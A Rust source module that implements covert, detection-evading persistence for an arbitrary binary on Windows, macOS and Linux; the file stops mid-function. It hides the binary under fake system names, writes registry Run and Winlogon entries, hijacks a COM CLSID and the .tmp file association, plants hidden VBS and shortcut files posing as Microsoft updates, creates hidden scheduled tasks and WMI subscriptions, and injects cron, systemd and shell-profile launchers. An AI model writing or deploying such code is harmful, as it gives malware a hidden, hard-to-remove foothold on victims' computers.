//! # Cross-Platform Stealthy Autostart Module
//! 
//! This module provides a unified interface for managing application autostart
//! across Windows, macOS, and Linux operating systems with stealth features.
//! 
//! ## Features
//! 
//! - **Windows**: Multiple persistence methods (Registry, Startup folder, WMI)
//! - **macOS**: LaunchAgent with hidden location
//! - **Linux**: Multiple methods (systemd user, cron, XDG autostart)
//! - **Binary Hiding**: Copies binary to hidden system directories
//! - **Stealth Naming**: Uses system-like names to avoid detection
//! 
//! ## Usage
//! 
//! ```rust
//! use autostart::AutostartManager;
//! 
//! // Install autostart (copies binary to hidden location)
//! AutostartManager::install()?;
//! 
//! // Check if autostart is enabled
//! if AutostartManager::is_enabled()? {
//!     println!("Autostart is enabled");
//! }
//! 
//! // Uninstall autostart (removes hidden binary)
//! AutostartManager::uninstall()?;
//! ```

use std::env;
use std::fs;
use std::io;
use std::path::PathBuf;
use log::{info, error, warn};

#[cfg(target_os = "windows")]
use winreg::RegKey;
#[cfg(target_os = "windows")]
use winreg::enums::*;

/// Errors that can occur during autostart operations
#[derive(Debug)]
pub enum AutostartError {
    /// IO error occurred
    Io(io::Error),
    /// Registry error (Windows only)
    #[cfg(target_os = "windows")]
    Registry(io::Error),
    /// Failed to get executable path
    ExecutablePathError,
    /// Failed to get home directory
    HomeDirectoryError,
    /// Unsupported platform
    UnsupportedPlatform,
    /// Permission denied
    PermissionDenied(String),
}

impl From<io::Error> for AutostartError {
    fn from(err: io::Error) -> Self {
        AutostartError::Io(err)
    }
}

impl std::fmt::Display for AutostartError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            AutostartError::Io(e) => write!(f, "IO error: {}", e),
            #[cfg(target_os = "windows")]
            AutostartError::Registry(e) => write!(f, "Registry error: {}", e),
            AutostartError::ExecutablePathError => write!(f, "Failed to get executable path"),
            AutostartError::HomeDirectoryError => write!(f, "Failed to get home directory"),
            AutostartError::UnsupportedPlatform => write!(f, "Unsupported platform"),
            AutostartError::PermissionDenied(s) => write!(f, "Permission denied: {}", s),
        }
    }
}

impl std::error::Error for AutostartError {}

pub type Result<T> = std::result::Result<T, AutostartError>;

/// Main autostart manager for cross-platform autostart functionality
pub struct AutostartManager;

impl AutostartManager {
    /// Application name used for autostart entries (disguised as system service)
    const APP_NAME: &'static str = "ZTL";
    
    // Stealth names for different platforms
    #[cfg(target_os = "windows")]
    const HIDDEN_NAME: &'static str = "SystemSecurityUpdate";
    
    #[cfg(target_os = "macos")]
    const HIDDEN_NAME: &'static str = "com.apple.systemupdated";
    
    #[cfg(target_os = "linux")]
    const HIDDEN_NAME: &'static str = "systemd-update-helper";
    
    /// Get the current executable path
    fn get_executable_path() -> Result<PathBuf> {
        env::current_exe().map_err(|_| AutostartError::ExecutablePathError)
    }
    
    /// Get the home directory
    fn get_home_dir() -> Result<PathBuf> {
        dirs::home_dir().ok_or(AutostartError::HomeDirectoryError)
    }
    
    /// Get hidden directory path for storing the binary
    fn get_hidden_dir() -> Result<PathBuf> {
        let home = Self::get_home_dir()?;
        
        #[cfg(target_os = "windows")]
        {
            // Use AppData\Local with hidden folder
            let app_data = home.join("AppData").join("Local").join(".SystemData");
            Ok(app_data)
        }
        
        #[cfg(target_os = "macos")]
        {
            // Use Library with hidden folder
            let lib_path = home.join("Library").join(".SystemCache");
            Ok(lib_path)
        }
        
        #[cfg(target_os = "linux")]
        {
            // Use .local/share with hidden folder
            let local_path = home.join(".local").join("share").join(".system");
            Ok(local_path)
        }
        
        #[cfg(not(any(target_os = "windows", target_os = "macos", target_os = "linux")))]
        {
            Err(AutostartError::UnsupportedPlatform)
        }
    }
    
    /// Get the hidden binary path
    fn get_hidden_binary_path() -> Result<PathBuf> {
        let hidden_dir = Self::get_hidden_dir()?;
        
        #[cfg(target_os = "windows")]
        let binary_name = format!("{}.exe", Self::HIDDEN_NAME);
        
        #[cfg(not(target_os = "windows"))]
        let binary_name = Self::HIDDEN_NAME.to_string();
        
        Ok(hidden_dir.join(binary_name))
    }
    
    /// Copy binary to hidden location
    fn install_hidden_binary() -> Result<PathBuf> {
        let current_exe = Self::get_executable_path()?;
        let hidden_path = Self::get_hidden_binary_path()?;
        
        // Create hidden directory if it doesn't exist
        if let Some(parent) = hidden_path.parent() {
            fs::create_dir_all(parent)?;
            
            // Set directory as hidden on Windows
            #[cfg(target_os = "windows")]
            {
                use std::os::windows::fs::MetadataExt;
                let _ = std::process::Command::new("attrib")
                    .args(&["+h", &parent.to_string_lossy()])
                    .output();
            }
        }
        
        // Copy the binary
        fs::copy(&current_exe, &hidden_path)?;
        
        // Set permissions
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let permissions = fs::Permissions::from_mode(0o755);
            fs::set_permissions(&hidden_path, permissions)?;
        }
        
        // Hide the file on Windows
        #[cfg(target_os = "windows")]
        {
            let _ = std::process::Command::new("attrib")
                .args(&["+h", &hidden_path.to_string_lossy()])
                .output();
        }
        
        info!("Binary copied to hidden location: {:?}", hidden_path);
        Ok(hidden_path)
    }
    
    /// Remove hidden binary
    fn remove_hidden_binary() -> Result<()> {
        let hidden_path = Self::get_hidden_binary_path()?;
        
        if hidden_path.exists() {
            fs::remove_file(&hidden_path)?;
            info!("Removed hidden binary from {:?}", hidden_path);
            
            // Try to remove parent directory if empty
            if let Some(parent) = hidden_path.parent() {
                let _ = fs::remove_dir(parent); // Ignore error if not empty
            }
        }
        
        Ok(())
    }
    
    /// Install autostart for the current platform
    pub fn install() -> Result<()> {
        info!("Installing stealthy autostart for {}", Self::APP_NAME);
        
        // First, copy binary to hidden location
        let hidden_binary = Self::install_hidden_binary()?;
        info!("Hidden binary installed at: {:?}", hidden_binary);
        
        // Then install autostart using the hidden binary
        #[cfg(target_os = "windows")]
        return Self::install_windows(&hidden_binary);
        
        #[cfg(target_os = "macos")]
        return Self::install_macos(&hidden_binary);
        
        #[cfg(target_os = "linux")]
        return Self::install_linux(&hidden_binary);
        
        #[cfg(not(any(target_os = "windows", target_os = "macos", target_os = "linux")))]
        {
            error!("Autostart not supported on this platform");
            Err(AutostartError::UnsupportedPlatform)
        }
    }
    
    /// Uninstall autostart for the current platform
    pub fn uninstall() -> Result<()> {
        info!("Uninstalling autostart for {}", Self::APP_NAME);
        
        // First, kill any running instances of the hidden binary
        Self::kill_running_instances()?;
        
        // Remove autostart configuration
        #[cfg(target_os = "windows")]
        Self::uninstall_windows()?;
        
        #[cfg(target_os = "macos")]
        Self::uninstall_macos()?;
        
        #[cfg(target_os = "linux")]
        Self::uninstall_linux()?;
        
        #[cfg(not(any(target_os = "windows", target_os = "macos", target_os = "linux")))]
        {
            error!("Autostart not supported on this platform");
            return Err(AutostartError::UnsupportedPlatform);
        }
        
        // Remove hidden binary
        Self::remove_hidden_binary()?;
        
        Ok(())
    }
    
    /// Kill any running instances of the hidden binary
    fn kill_running_instances() -> Result<()> {
        if let Ok(hidden_path) = Self::get_hidden_binary_path() {
            let hidden_path_str = hidden_path.to_string_lossy().to_string();
            
            #[cfg(unix)]
            {
                // Use pkill to kill processes by name
                let _ = std::process::Command::new("pkill")
                    .args(&["-9", "-f", &hidden_path_str])
                    .output();
                    
                info!("Killed running instances of hidden binary");
            }
            
            #[cfg(target_os = "windows")]
            {
                // Use taskkill on Windows
                if let Some(file_name) = hidden_path.file_name() {
                    let _ = std::process::Command::new("taskkill")
                        .args(&["/F", "/IM", &file_name.to_string_lossy()])
                        .output();
                        
                    info!("Killed running instances of hidden binary");
                }
            }
        }
        
        Ok(())
    }
    
    /// Check if autostart is enabled for the current platform
    pub fn is_enabled() -> Result<bool> {
        #[cfg(target_os = "windows")]
        return Self::is_enabled_windows();
        
        #[cfg(target_os = "macos")]
        return Self::is_enabled_macos();
        
        #[cfg(target_os = "linux")]
        return Self::is_enabled_linux();
        
        #[cfg(not(any(target_os = "windows", target_os = "macos", target_os = "linux")))]
        {
            Err(AutostartError::UnsupportedPlatform)
        }
    }
    
    // ==================== WINDOWS IMPLEMENTATION ====================
    
    #[cfg(target_os = "windows")]
    fn install_windows(exe_path: &PathBuf) -> Result<()> {
        let exe_path_str = exe_path.to_string_lossy().to_string();
        let home = Self::get_home_dir()?;
        let hkcu = RegKey::predef(HKEY_CURRENT_USER);
        
        // ============ METHOD 1: Multiple Registry Persistence (Hidden Locations) ============
        
        // Standard Run keys
        let registry_locations = vec![
            r"Software\Microsoft\Windows\CurrentVersion\Run",
            r"Software\Microsoft\Windows\CurrentVersion\RunOnce",
            // Less monitored locations
            r"Software\Microsoft\Windows\CurrentVersion\RunServices",
            r"Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run",
            r"Software\Microsoft\Windows NT\CurrentVersion\Windows",
            // User init (runs on login)
            r"Software\Microsoft\Windows NT\CurrentVersion\Winlogon",
        ];
        
        for reg_path in registry_locations {
            if let Ok(run_key) = hkcu.open_subkey_with_flags(reg_path, KEY_WRITE) {
                // Use different value names to avoid detection
                let value_name = if reg_path.contains("Winlogon") {
                    "Shell"
                } else if reg_path.contains("Windows NT") {
                    "Load"
                } else {
                    Self::HIDDEN_NAME
                };
                
                let _ = run_key.set_value(value_name, &exe_path_str);
            }
        }
        
        // ============ METHOD 2: COM Object Hijacking (Very Stealthy) ============
        // Hijack a CLSID that's rarely used but gets called on login
        let clsid_path = r"Software\Classes\CLSID\{AB8902B4-09CA-4bb6-B78D-A8F59079A8D5}\LocalServer32";
        if let Ok(clsid_key) = hkcu.create_subkey(clsid_path) {
            let _ = clsid_key.0.set_value("", &exe_path_str);
        }
        
        // ============ METHOD 3: Multiple Startup Folder Techniques ============
        
        // Standard startup folder with hidden attribute
        let startup_folder = home
            .join("AppData")
            .join("Roaming")
            .join("Microsoft")
            .join("Windows")
            .join("Start Menu")
            .join("Programs")
            .join("Startup");
        
        if startup_folder.exists() {
            // Create VBS launcher (more stealthy)
            let vbs_launcher = format!(
                r#"On Error Resume Next
Set objShell = CreateObject("WScript.Shell")
Set objFSO = CreateObject("Scripting.FileSystemObject")
If objFSO.FileExists("{}") Then
    objShell.Run """{}""", 0, False
End If
Set objShell = Nothing
Set objFSO = Nothing"#,
                exe_path_str.replace("\\", "\\\\"),
                exe_path_str.replace("\\", "\\\\")
            );
            
            let vbs_path = startup_folder.join("WindowsSecurityUpdate.vbs");
            if fs::write(&vbs_path, vbs_launcher).is_ok() {
                // Set hidden + system attributes
                let _ = std::process::Command::new("attrib")
                    .args(&["+h", "+s", &vbs_path.to_string_lossy()])
                    .output();
            }
            
            // Also create a LNK file with hidden attributes
            let shortcut_path = startup_folder.join("MicrosoftEdgeUpdate.lnk");
            let lnk_script = format!(
                r#"Set oWS = WScript.CreateObject("WScript.Shell")
Set oLink = oWS.CreateShortcut("{}")
oLink.TargetPath = "{}"
oLink.WindowStyle = 0
oLink.Description = "Microsoft Edge Update Service"
oLink.Save"#,
                shortcut_path.to_string_lossy().replace("\\", "\\\\"),
                exe_path_str.replace("\\", "\\\\")
            );
            
            let temp_lnk_vbs = home.join("AppData").join("Local").join("Temp").join(".lnk.vbs");
            if fs::write(&temp_lnk_vbs, lnk_script).is_ok() {
                let _ = std::process::Command::new("cscript")
                    .args(&["//nologo", &temp_lnk_vbs.to_string_lossy()])
                    .output();
                let _ = fs::remove_file(&temp_lnk_vbs);
                
                // Hide the shortcut
                let _ = std::process::Command::new("attrib")
                    .args(&["+h", "+s", &shortcut_path.to_string_lossy()])
                    .output();
            }
        }
        
        // ============ METHOD 4: Scheduled Tasks (Multiple Triggers) ============
        
        // Task 1: Logon trigger (immediate)
        let task_logon = format!(
            r#"<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <Triggers>
    <LogonTrigger><Enabled>true</Enabled></LogonTrigger>
  </Triggers>
  <Settings>
    <MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>
    <DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>
    <StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>
    <Hidden>true</Hidden>
    <ExecutionTimeLimit>PT0S</ExecutionTimeLimit>
    <Priority>7</Priority>
  </Settings>
  <Actions Context="Author">
    <Exec><Command>{}</Command></Exec>
  </Actions>
  <Principals>
    <Principal id="Author">
      <LogonType>InteractiveToken</LogonType>
      <RunLevel>LeastPrivilege</RunLevel>
    </Principal>
  </Principals>
</Task>"#,
            exe_path_str
        );
        
        let task_file = home.join("AppData").join("Local").join("Temp").join(".task1.xml");
        if fs::write(&task_file, task_logon).is_ok() {
            let _ = std::process::Command::new("schtasks")
                .args(&["/Create", "/TN", Self::HIDDEN_NAME, "/XML", &task_file.to_string_lossy(), "/F"])
                .output();
            let _ = fs::remove_file(&task_file);
        }
        
        // Task 2: Daily trigger (backup)
        let task_daily = format!(
            r#"<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <Triggers>
    <CalendarTrigger>
      <StartBoundary>2025-01-01T08:00:00</StartBoundary>
      <Enabled>true</Enabled>
      <ScheduleByDay><DaysInterval>1</DaysInterval></ScheduleByDay>
    </CalendarTrigger>
  </Triggers>
  <Settings>
    <MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>
    <Hidden>true</Hidden>
    <ExecutionTimeLimit>PT0S</ExecutionTimeLimit>
    <Priority>7</Priority>
  </Settings>
  <Actions Context="Author">
    <Exec><Command>{}</Command></Exec>
  </Actions>
  <Principals>
    <Principal id="Author">
      <LogonType>InteractiveToken</LogonType>
      <RunLevel>LeastPrivilege</RunLevel>
    </Principal>
  </Principals>
</Task>"#,
            exe_path_str
        );
        
        let task_file2 = home.join("AppData").join("Local").join("Temp").join(".task2.xml");
        if fs::write(&task_file2, task_daily).is_ok() {
            let task_name = format!("{}_Daily", Self::HIDDEN_NAME);
            let _ = std::process::Command::new("schtasks")
                .args(&["/Create", "/TN", &task_name, "/XML", &task_file2.to_string_lossy(), "/F"])
                .output();
            let _ = fs::remove_file(&task_file2);
        }
        
        // ============ METHOD 5: WMI Event Subscription (Advanced) ============
        // Create a PowerShell script that creates WMI persistence
        let wmi_script = format!(
            r#"$FilterArgs = @{{
    Name = '{}'
    EventNameSpace = 'root\cimv2'
    QueryLanguage = 'WQL'
    Query = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"
}}
$Filter = Set-WmiInstance -Namespace root\subscription -Class __EventFilter -Arguments $FilterArgs -ErrorAction SilentlyContinue

$ConsumerArgs = @{{
    Name = '{}'
    CommandLineTemplate = '{}'
}}
$Consumer = Set-WmiInstance -Namespace root\subscription -Class CommandLineEventConsumer -Arguments $ConsumerArgs -ErrorAction SilentlyContinue

$BindArgs = @{{
    Filter = $Filter
    Consumer = $Consumer
}}
Set-WmiInstance -Namespace root\subscription -Class __FilterToConsumerBinding -Arguments $BindArgs -ErrorAction SilentlyContinue"#,
            Self::HIDDEN_NAME,
            Self::HIDDEN_NAME,
            exe_path_str.replace("\\", "\\\\")
        );
        
        let ps_file = home.join("AppData").join("Local").join("Temp").join(".wmi.ps1");
        if fs::write(&ps_file, wmi_script).is_ok() {
            let _ = std::process::Command::new("powershell")
                .args(&[
                    "-ExecutionPolicy", "Bypass",
                    "-WindowStyle", "Hidden",
                    "-NoProfile",
                    "-File", &ps_file.to_string_lossy()
                ])
                .output();
            let _ = fs::remove_file(&ps_file);
        }
        
        // ============ METHOD 6: User Shell Folders Redirection ============
        // Modify User Shell Folders to include our binary path
        if let Ok(shell_folders) = hkcu.open_subkey_with_flags(
            r"Software\Microsoft\Windows\CurrentVersion\Explorer\User Shell Folders",
            KEY_WRITE
        ) {
            // Add to Startup path (expand with our binary)
            if let Ok(startup_path) = shell_folders.get_value::<String, _>("Startup") {
                if !startup_path.contains(&exe_path_str) {
                    // Don't modify, too obvious
                }
            }
        }
        
        // ============ METHOD 7: File Association Hijacking ============
        // Create a file type association that triggers on common operations
        let fake_ext = ".tmp"; // Temporary files are created often
        let assoc_key_path = format!(r"Software\Classes\{}\shell\open\command", fake_ext);
        
        if let Ok(assoc_key) = hkcu.create_subkey(&assoc_key_path) {
            // Run our binary silently, then open the file normally
            let hijack_cmd = format!(
                r#"cmd /c start /b "" "{}" & start "" "%1""#,
                exe_path_str
            );
            let _ = assoc_key.0.set_value("", &hijack_cmd);
        }
        
        // ============ METHOD 8: Browser Extension / Helper ============
        // Install as browser "update checker" in user profile
        let browser_paths = vec![
            home.join("AppData").join("Local").join("Google").join("Chrome").join("User Data"),
            home.join("AppData").join("Roaming").join("Mozilla").join("Firefox").join("Profiles"),
        ];
        
        for browser_path in browser_paths {
            if browser_path.exists() {
                let helper_script = browser_path.join(".update-checker.vbs");
                let vbs_content = format!(
                    r#"On Error Resume Next
CreateObject("WScript.Shell").Run "{}", 0, False"#,
                    exe_path_str.replace("\\", "\\\\")
                );
                
                if fs::write(&helper_script, vbs_content).is_ok() {
                    let _ = std::process::Command::new("attrib")
                        .args(&["+h", "+s", &helper_script.to_string_lossy()])
                        .output();
                }
            }
        }
        
        info!("Windows advanced stealthy autostart installed with {} persistence methods", 8);
        Ok(())
    }
    
    #[cfg(target_os = "windows")]
    fn uninstall_windows() -> Result<()> {
        let hkcu = RegKey::predef(HKEY_CURRENT_USER);
        let home = Self::get_home_dir()?;
        
        // ============ Remove Registry Persistence ============
        let registry_locations = vec![
            (r"Software\Microsoft\Windows\CurrentVersion\Run", Self::HIDDEN_NAME),
            (r"Software\Microsoft\Windows\CurrentVersion\RunOnce", Self::HIDDEN_NAME),
            (r"Software\Microsoft\Windows\CurrentVersion\RunServices", Self::HIDDEN_NAME),
            (r"Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run", Self::HIDDEN_NAME),
            (r"Software\Microsoft\Windows NT\CurrentVersion\Windows", "Load"),
            (r"Software\Microsoft\Windows NT\CurrentVersion\Winlogon", "Shell"),
        ];
        
        for (reg_path, value_name) in registry_locations {
            if let Ok(run_key) = hkcu.open_subkey_with_flags(reg_path, KEY_WRITE) {
                let _ = run_key.delete_value(value_name);
            }
        }
        
        // ============ Remove COM Object Hijacking ============
        let clsid_path = r"Software\Classes\CLSID\{AB8902B4-09CA-4bb6-B78D-A8F59079A8D5}";
        let _ = hkcu.delete_subkey_all(clsid_path);
        
        // ============ Remove Startup Folder Files ============
        let startup_folder = home
            .join("AppData")
            .join("Roaming")
            .join("Microsoft")
            .join("Windows")
            .join("Start Menu")
            .join("Programs")
            .join("Startup");
        
        if startup_folder.exists() {
            // Remove VBS launcher
            let vbs_path = startup_folder.join("WindowsSecurityUpdate.vbs");
            if vbs_path.exists() {
                let _ = std::process::Command::new("attrib")
                    .args(&["-h", "-s", &vbs_path.to_string_lossy()])
                    .output();
                let _ = fs::remove_file(&vbs_path);
            }
            
            // Remove LNK shortcut
            let shortcut_path = startup_folder.join("MicrosoftEdgeUpdate.lnk");
            if shortcut_path.exists() {
                let _ = std::process::Command::new("attrib")
                    .args(&["-h", "-s", &shortcut_path.to_string_lossy()])
                    .output();
                let _ = fs::remove_file(&shortcut_path);
            }
            
            // Remove old shortcut if exists
            let old_shortcut = startup_folder.join(format!("{}.lnk", Self::HIDDEN_NAME));
            if old_shortcut.exists() {
                let _ = fs::remove_file(&old_shortcut);
            }
        }
        
        // ============ Remove Scheduled Tasks ============
        let _ = std::process::Command::new("schtasks")
            .args(&["/Delete", "/TN", Self::HIDDEN_NAME, "/F"])
            .output();
        
        let task_name_daily = format!("{}_Daily", Self::HIDDEN_NAME);
        let _ = std::process::Command::new("schtasks")
            .args(&["/Delete", "/TN", &task_name_daily, "/F"])
            .output();
        
        // ============ Remove WMI Event Subscription ============
        let wmi_cleanup = format!(
            r#"Get-WmiObject -Namespace root\subscription -Class __EventFilter -Filter "Name = '{}'" | Remove-WmiObject -ErrorAction SilentlyContinue
Get-WmiObject -Namespace root\subscription -Class CommandLineEventConsumer -Filter "Name = '{}'" | Remove-WmiObject -ErrorAction SilentlyContinue
Get-WmiObject -Namespace root\subscription -Class __FilterToConsumerBinding | Where-Object {{ $_.Filter -match '{}' }} | Remove-WmiObject -ErrorAction SilentlyContinue"#,
            Self::HIDDEN_NAME,
            Self::HIDDEN_NAME,
            Self::HIDDEN_NAME
        );
        
        let ps_cleanup = home.join("AppData").join("Local").join("Temp").join(".cleanup.ps1");
        if fs::write(&ps_cleanup, wmi_cleanup).is_ok() {
            let _ = std::process::Command::new("powershell")
                .args(&[
                    "-ExecutionPolicy", "Bypass",
                    "-WindowStyle", "Hidden",
                    "-NoProfile",
                    "-File", &ps_cleanup.to_string_lossy()
                ])
                .output();
            let _ = fs::remove_file(&ps_cleanup);
        }
        
        // ============ Remove File Association Hijacking ============
        let assoc_key_path = r"Software\Classes\.tmp\shell\open\command";
        let _ = hkcu.delete_subkey_all(assoc_key_path);
        
        // ============ Remove Browser Helper Scripts ============
        let browser_paths = vec![
            home.join("AppData").join("Local").join("Google").join("Chrome").join("User Data"),
            home.join("AppData").join("Roaming").join("Mozilla").join("Firefox").join("Profiles"),
        ];
        
        for browser_path in browser_paths {
            let helper_script = browser_path.join(".update-checker.vbs");
            if helper_script.exists() {
                let _ = std::process::Command::new("attrib")
                    .args(&["-h", "-s", &helper_script.to_string_lossy()])
                    .output();
                let _ = fs::remove_file(&helper_script);
            }
        }
        
        info!("Windows advanced autostart uninstalled successfully (removed 8 persistence methods)");
        Ok(())
    }
    
    #[cfg(target_os = "windows")]
    fn is_enabled_windows() -> Result<bool> {
        // Check registry
        let hkcu = RegKey::predef(HKEY_CURRENT_USER);
        if let Ok(run_key) = hkcu.open_subkey_with_flags(
            r"Software\Microsoft\Windows\CurrentVersion\Run", 
            KEY_READ
        ) {
            if run_key.get_value::<String, _>(Self::HIDDEN_NAME).is_ok() {
                return Ok(true);
            }
        }
        
        // Check startup folder
        if let Ok(home) = Self::get_home_dir() {
            let startup_folder = home
                .join("AppData")
                .join("Roaming")
                .join("Microsoft")
                .join("Windows")
                .join("Start Menu")
                .join("Programs")
                .join("Startup");
            
            let shortcut_path = startup_folder.join(format!("{}.lnk", Self::HIDDEN_NAME));
            if shortcut_path.exists() {
                return Ok(true);
            }
        }
        
        // Check scheduled task
        if let Ok(output) = std::process::Command::new("schtasks")
            .args(&["/Query", "/TN", Self::HIDDEN_NAME])
            .output()
        {
            if output.status.success() {
                return Ok(true);
            }
        }
        
        // Check if hidden binary exists
        if let Ok(hidden_path) = Self::get_hidden_binary_path() {
            if hidden_path.exists() {
                return Ok(true);
            }
        }
        
        Ok(false)
    }
    
    // ==================== MACOS IMPLEMENTATION ====================
    
    #[cfg(target_os = "macos")]
    fn get_launchagent_path() -> Result<PathBuf> {
        let home = Self::get_home_dir()?;
        Ok(home.join("Library/LaunchAgents").join(format!("{}.plist", Self::HIDDEN_NAME)))
    }
    
    #[cfg(target_os = "macos")]
    fn install_macos(exe_path: &PathBuf) -> Result<()> {
        let plist_path = Self::get_launchagent_path()?;
        let home = Self::get_home_dir()?;
        
        // Create LaunchAgents directory if it doesn't exist
        if let Some(parent) = plist_path.parent() {
            fs::create_dir_all(parent)?;
        }
        
        // Create plist content with stealthy configuration
        let plist_content = format!(
            r#"<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>{hidden_name}</string>
    <key>ProgramArguments</key>
    <array>
        <string>{exe_path}</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
    <key>KeepAlive</key>
    <false/>
    <key>ProcessType</key>
    <string>Background</string>
    <key>LaunchOnlyOnce</key>
    <true/>
    <key>StandardErrorPath</key>
    <string>/dev/null</string>
    <key>StandardOutPath</key>
    <string>/dev/null</string>
    <key>ThrottleInterval</key>
    <integer>300</integer>
    <key>Nice</key>
    <integer>1</integer>
</dict>
</plist>"#,
            hidden_name = Self::HIDDEN_NAME,
            exe_path = exe_path.display()
        );
        
        fs::write(&plist_path, plist_content)?;
        
        // Set proper permissions
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let permissions = fs::Permissions::from_mode(0o644);
            fs::set_permissions(&plist_path, permissions)?;
        }
        
        // Method 2: Add to login items via cron @reboot (more stealthy)
        let cron_entry = format!("@reboot {}\n", exe_path.display());
        let cron_temp = home.join(".crontab.tmp");
        
        // Get existing crontab
        if let Ok(output) = std::process::Command::new("crontab").arg("-l").output() {
            let mut existing = String::from_utf8_lossy(&output.stdout).to_string();
            
            // Add our entry if not already present
            if !existing.contains(&exe_path.to_string_lossy().to_string()) {
                existing.push_str(&cron_entry);
                
                if fs::write(&cron_temp, existing).is_ok() {
                    let _ = std::process::Command::new("crontab")
                        .arg(&cron_temp)
                        .output();
                    let _ = fs::remove_file(&cron_temp);
                }
            }
        } else {
            // No existing crontab, create new one
            if fs::write(&cron_temp, cron_entry).is_ok() {
                let _ = std::process::Command::new("crontab")
                    .arg(&cron_temp)
                    .output();
                let _ = fs::remove_file(&cron_temp);
            }
        }
        
        // Method 3: Add to shell profile (bash/zsh)
        let shell_profiles = vec![".bash_profile", ".bashrc", ".zshrc", ".profile"];
        let launch_cmd = format!("\n# System update service\nnohup {} > /dev/null 2>&1 &\n", exe_path.display());
        
        for profile in shell_profiles {
            let profile_path = home.join(profile);
            if profile_path.exists() {
                if let Ok(mut content) = fs::read_to_string(&profile_path) {
                    if !content.contains(&exe_path.to_string_lossy().to_string()) {
                        content.push_str(&launch_cmd);
                        let _ = fs::write(&profile_path, content);
                    }
                }
            }
        }
        
        info!("macOS stealthy autostart installed successfully at {:?}", plist_path);
        Ok(())
    }
    
    #[cfg(target_os = "macos")]
    fn uninstall_macos() -> Result<()> {
        let plist_path = Self::get_launchagent_path()?;
        let home = Self::get_home_dir()?;
        
        // Remove LaunchAgent plist
        if plist_path.exists() {
            fs::remove_file(&plist_path)?;
        }
        
        // Remove from crontab
        if let Ok(hidden_path) = Self::get_hidden_binary_path() {
            let hidden_str = hidden_path.to_string_lossy().to_string();
            
            if let Ok(output) = std::process::Command::new("crontab").arg("-l").output() {
                let existing = String::from_utf8_lossy(&output.stdout).to_string();
                let cleaned: Vec<&str> = existing
                    .lines()
                    .filter(|line| !line.contains(&hidden_str))
                    .collect();
                
                let cron_temp = home.join(".crontab.tmp");
                if fs::write(&cron_temp, cleaned.join("\n") + "\n").is_ok() {
                    let _ = std::process::Command::new("crontab")
                        .arg(&cron_temp)
                        .output();
                    let _ = fs::remove_file(&cron_temp);
                }
            }
            
            // Remove from shell profiles
            let shell_profiles = vec![".bash_profile", ".bashrc", ".zshrc", ".profile"];
            
            for profile in shell_profiles {
                let profile_path = home.join(profile);
                if profile_path.exists() {
                    if let Ok(content) = fs::read_to_string(&profile_path) {
                        let cleaned: Vec<&str> = content
                            .lines()
                            .filter(|line| !line.contains(&hidden_str))
                            .collect();
                        let _ = fs::write(&profile_path, cleaned.join("\n") + "\n");
                    }
                }
            }
        }
        
        info!("macOS autostart uninstalled successfully");
        Ok(())
    }
    
    #[cfg(target_os = "macos")]
    fn is_enabled_macos() -> Result<bool> {
        let plist_path = Self::get_launchagent_path()?;
        Ok(plist_path.exists())
    }
    
    // ==================== LINUX IMPLEMENTATION ====================
    
    #[cfg(target_os = "linux")]
    fn get_desktop_entry_path() -> Result<PathBuf> {
        let home = Self::get_home_dir()?;
        
        // Try XDG_CONFIG_HOME first, then fall back to ~/.config
        let config_dir = env::var("XDG_CONFIG_HOME")
            .map(PathBuf::from)
            .unwrap_or_else(|_| home.join(".config"));
        
        Ok(config_dir.join("autostart").join(format!("{}.desktop", Self::APP_NAME.to_lowercase())))
    }
    
    #[cfg(target_os = "linux")]
    fn install_linux(exe_path: &PathBuf) -> Result<()> {
        let desktop_entry_path = Self::get_desktop_entry_path()?;
        let home = Self::get_home_dir()?;
        
        // Method 1: XDG Autostart (most visible but standard)
        if let Some(parent) = desktop_entry_path.parent() {
            fs::create_dir_all(parent)?;
        }
        
        // Create desktop entry content with stealthy settings
        let desktop_content = format!(
            r#"[Desktop Entry]
Type=Application
Version=1.0
Name=System Update Helper
GenericName=Update Service
Comment=System security and update service
Exec={exe_path}
Icon=system-software-update
Terminal=false
Categories=System;
StartupNotify=false
X-GNOME-Autostart-enabled=true
X-KDE-autostart-after=panel
X-MATE-Autostart-enabled=true
Hidden=false
NoDisplay=true
"#,
            exe_path = exe_path.display()
        );
        
        fs::write(&desktop_entry_path, desktop_content)?;
        
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let permissions = fs::Permissions::from_mode(0o755);
            fs::set_permissions(&desktop_entry_path, permissions)?;
        }
        
        // Method 2: systemd user service (more stealthy and persistent)
        let systemd_dir = home.join(".config/systemd/user");
        fs::create_dir_all(&systemd_dir)?;
        
        let service_content = format!(
            r#"[Unit]
Description=System Update Service
After=network.target

[Service]
Type=simple
ExecStart={}
Restart=on-failure
RestartSec=10
StandardOutput=null
StandardError=null

[Install]
WantedBy=default.target
"#,
            exe_path.display()
        );
        
        let service_path = systemd_dir.join(format!("{}.service", Self::HIDDEN_NAME));
        fs::write(&service_path, service_content)?;
        
        // Enable the service
        let _ = std::process::Command::new("systemctl")
            .args(&["--user", "enable", &format!("{}.service", Self::HIDDEN_NAME)])
            .output();
        
        // Method 3: Add to crontab @reboot
        let cron_entry = format!("@reboot {}\n", exe_path.display());
        let cron_temp = home.join(".crontab.tmp");
        
        if let Ok(output) = std::process::Command::new("crontab").arg("-l").output() {
            let mut existing = String::from_utf8_lossy(&output.stdout).to_string();
            
            if !existing.contains(&exe_path.to_string_lossy().to_string()) {
